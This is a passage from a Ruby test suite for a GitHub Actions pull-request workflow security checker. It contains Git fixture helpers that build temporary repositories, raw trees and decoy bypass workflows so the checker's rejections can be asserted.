          "-c", "protocol.file.allow=always", "--git-dir=#{git_dir}", *arguments
        ],
        @budget,
        watch: @store_quota&.method(:check!)
      )
      return stdout if status.success?

      raise "local trusted Git failed: #{stderr.lines.first.to_s.strip}"
    end
  end

  def with_transport_source
    Dir.mktmpdir("transport-source") do |source|
      transport_git(source, "init", "--quiet")
      yield source
    end
  end

  def write_transport_file(root, path, contents)
    absolute = File.join(root, path)
    FileUtils.mkdir_p(File.dirname(absolute))
    File.binwrite(absolute, contents)
  end

  def transport_commit(root, message)
    transport_git(root, "add", "--all")
    transport_git(root, "commit", "--quiet", "-m", message)
  end

  def transport_git(root, *arguments, stdin_data: "")
    stdout, stderr, status = Open3.capture3(
      {
        "GIT_CONFIG_GLOBAL" => "/dev/null",
        "GIT_CONFIG_NOSYSTEM" => "1",
        "LC_ALL" => "C",
        "PATH" => "/usr/bin:/bin"
      },
      RepositoryWorkflowSecurityChecker::GIT,
      "-C", root,
      "-c", "core.hooksPath=/dev/null",
      "-c", "user.name=Workflow Security Test",
      "-c", "user.email=workflow-security@example.invalid",
      *arguments,
      stdin_data: stdin_data,
      unsetenv_others: true,
      binmode: true
    )
    raise "fixture git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

    stdout
  end

  def transport_object_exists?(git_dir, object)
    _stdout, _stderr, status = Open3.capture3(
      { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
      RepositoryWorkflowSecurityChecker::GIT,
      "--git-dir=#{git_dir}", "cat-file", "-e", "#{object}^{commit}",
      unsetenv_others: true,
      binmode: true
    )
    status.success?
  end

  def assert_candidate_workflow_bypass_rejected(job_line)
    with_candidate do |fixture|
      fixture.write_candidate_workflow(job_line: job_line)

      assert_error fixture.check_after_commit, "uses pull_request"
    end
  end

  def with_candidate
    Dir.mktmpdir("trusted-pr-test") do |root|
      fixture = CandidateFixture.new(root)
      yield fixture
    end
  end

  def assert_error(errors, message)
    assert errors.any? { |error| error.include?(message) },
           "expected #{message.inspect} in:\n#{errors.join("\n")}"
  end

  class CandidateFixture
    attr_reader :root, :git_dir

    def initialize(root)
      @root = root
      git("init", "--quiet")
      PullRequestWorkflowSecurityChecker::PROTECTED_PATHS.each do |path|
        if PullRequestWorkflowSecurityChecker::RUST_SECURITY_TREES.include?(path)
          write("#{path}/.trusted", "trusted #{path}\n")
          write("#{path}/.trusted-sibling", "trusted sibling #{path}\n")
        else
          contents = case path
          when ".github/workflows/pr-workflow-security.yml" then TRUSTED_WORKFLOW
          when "rust-toolchain.toml" then WorkflowSecurityChecker::TRUSTED_RUST_TOOLCHAIN_TOML
          else "trusted #{path}\n"
          end
          write(path, contents)
        end
      end
      PullRequestWorkflowSecurityChecker::RUST_SECURITY_EXISTING_BUILD_SCRIPTS.each do |path|
        write(path, "fn main() {}\n")
      end
      write(".github/workflows/ci.yml", PUSH_WORKFLOW)
      commit
      @trusted_commit = head
      @candidate_commit = @trusted_commit
      @git_dir = git("rev-parse", "--absolute-git-dir").strip
    end

    def write(path, contents)
      absolute = File.join(root, path)
      FileUtils.mkdir_p(File.dirname(absolute))
      File.write(absolute, contents)
    end

    def write_binary(path, contents)
      absolute = File.join(root, path)
      FileUtils.mkdir_p(File.dirname(absolute))
      File.binwrite(absolute, contents)
    end

    def write_sized(path, size)
      absolute = File.join(root, path)
      FileUtils.mkdir_p(File.dirname(absolute))
      File.open(absolute, "wb") do |file|
        file.write("name: oversized fixture\n")
        file.truncate(size)
      end
    end

    def delete(path)
      FileUtils.rm_rf(File.join(root, path))
    end

    def rename(source, destination)
      FileUtils.mkdir_p(File.dirname(File.join(root, destination)))
      File.rename(File.join(root, source), File.join(root, destination))
    end

    def symlink(target, path)
      absolute = File.join(root, path)
      FileUtils.mkdir_p(File.dirname(absolute))
      File.symlink(target, absolute)
    end

    def chmod(path, mode)
      File.chmod(mode, File.join(root, path))
    end

    def write_candidate_workflow(workflow_lines: [], job_line: "if: false", step_lines: [], run: "./scripts/check-github-actions.sh")
      job_lines = job_line.empty? ? [] : ["    #{job_line}"]
      steps = step_lines.map { |line| "        #{line}" }
      write(".github/workflows/ci.yml", <<~YAML)
        name: bypass
        on: pull_request
        permissions: { contents: read }
        #{workflow_lines.join("\n")}
        jobs:
          decoy:
            runs-on: ubuntu-latest
            steps: []
          security:
        #{job_lines.join("\n")}
            runs-on: ubuntu-latest
            steps:
              - run: #{run}
        #{steps.join("\n")}
      YAML
    end

    def commit
      git("add", "--all")
      git("commit", "--quiet", "-m", "candidate")
      @candidate_commit = head
    end

    def refresh_candidate_commit
      @candidate_commit = head
    end

    def commit_gitlink(path)
      object = head
      git("rm", "--quiet", "-r", "--cached", "--", path)
      git("update-index", "--add", "--cacheinfo", "160000,#{object},#{path}")
      git("commit", "--quiet", "-m", "candidate gitlink")
      refresh_candidate_commit
    end

    def commit_index_file(path, contents)
      blob = git_with_input("hash-object", "-w", "--stdin", stdin_data: contents).strip
      git("update-index", "--add", "--cacheinfo", "100644,#{blob},#{path}")
      git("commit", "--quiet", "-m", "candidate index entry")
      refresh_candidate_commit
    end

    def commit_node_executable_mode(mode)
      github = git("rev-parse", "HEAD:.github").strip
      manifest = git("rev-parse", "HEAD:actions/fixture/action.yml").strip
      executable = git("rev-parse", "HEAD:actions/fixture/index.js").strip
      fixture = write_raw_tree([
        ["100644", "action.yml", manifest],
        [mode, "index.js", executable]
      ])
      actions = write_raw_tree([["40000", "fixture", fixture]])
      tree = write_raw_tree([["40000", ".github", github], ["40000", "actions", actions]])
      commit = git_with_input("commit-tree", tree, "-p", head, stdin_data: "special mode\n").strip
      git("update-ref", "HEAD", commit)
      refresh_candidate_commit
    end

    def check_after_commit(**options)
      commit
      check(**options)
    end

    def check(
      budget: WorkflowResourceBudget.new,
      local_action_policies: WorkflowSecurityChecker::APPROVED_LOCAL_ACTIONS
    )
      PullRequestWorkflowSecurityChecker.new(
        trusted_root: root,
        trusted_commit: @trusted_commit,
        candidate_git_dir: git_dir,
        candidate_commit: @candidate_commit,
        local_action_policies: local_action_policies,
        budget: budget
      ).check
    end

    def head
      git("rev-parse", "HEAD").strip
    end

    def git(*arguments)
      stdout, stderr, status = Open3.capture3(
        { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
        RepositoryWorkflowSecurityChecker::GIT,
        "-C", root,
        "-c", "core.hooksPath=/dev/null",
        "-c", "user.name=Workflow Security Test",
        "-c", "user.email=workflow-security@example.invalid",
        *arguments,
        unsetenv_others: true,
        binmode: true
      )
      raise "git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

      stdout
    end

    def git_with_input(*arguments, stdin_data:)
      stdout, stderr, status = Open3.capture3(
        { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
        RepositoryWorkflowSecurityChecker::GIT,
        "-C", root,
        "-c", "core.hooksPath=/dev/null",
        "-c", "user.name=Workflow Security Test",
        "-c", "user.email=workflow-security@example.invalid",
        *arguments,
        stdin_data: stdin_data,
        unsetenv_others: true,
        binmode: true
      )
      raise "git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

      stdout
    end

    def write_raw_tree(entries)
      body = entries.sort_by { |_mode, name, _object| name.b }.each_with_object(+"".b) do |(mode, name, object), raw|
        raw << "#{mode} #{name}\0".b << [object].pack("H*")
      end
      git_with_input(
        "hash-object", "-t", "tree", "--literally", "-w", "--stdin",
        stdin_data: body
      ).strip
    end
  end
end
